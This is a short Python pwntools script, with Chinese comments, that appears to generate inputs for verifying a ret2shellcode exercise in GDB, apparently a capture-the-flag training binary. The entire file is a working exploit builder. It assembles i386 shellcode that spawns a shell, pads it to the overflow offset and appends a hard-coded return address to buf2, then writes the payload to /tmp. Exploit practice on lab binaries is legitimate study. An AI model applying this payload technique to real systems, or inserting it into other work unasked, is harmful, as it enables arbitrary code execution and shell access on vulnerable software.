#!/usr/bin/env python3
"""生成 ret2shellcode 的 GDB 验证输入。

输出：
    /tmp/ret2sc_in.txt        普通输入，用于查看栈帧/映射
    /tmp/ret2sc_payload.bin   44 字节 shellcode + 填充 + buf2 地址
"""

from pwn import asm, context, p32, shellcraft

context.arch = "i386"

shellcode = asm(shellcraft.sh())
assert len(shellcode) == 44, f"unexpected shellcode length: {len(shellcode)}"
assert b"\x00" not in shellcode and b"\n" not in shellcode

with open("/tmp/ret2sc_in.txt", "wb") as f:
    f.write(b"hello\n")

payload = shellcode.ljust(0x70, b"A") + p32(0x0804A080)
with open("/tmp/ret2sc_payload.bin", "wb") as f:
    f.write(payload)

print(f"shellcode: {len(shellcode)} bytes")
print(f"payload:   {len(payload)} bytes")
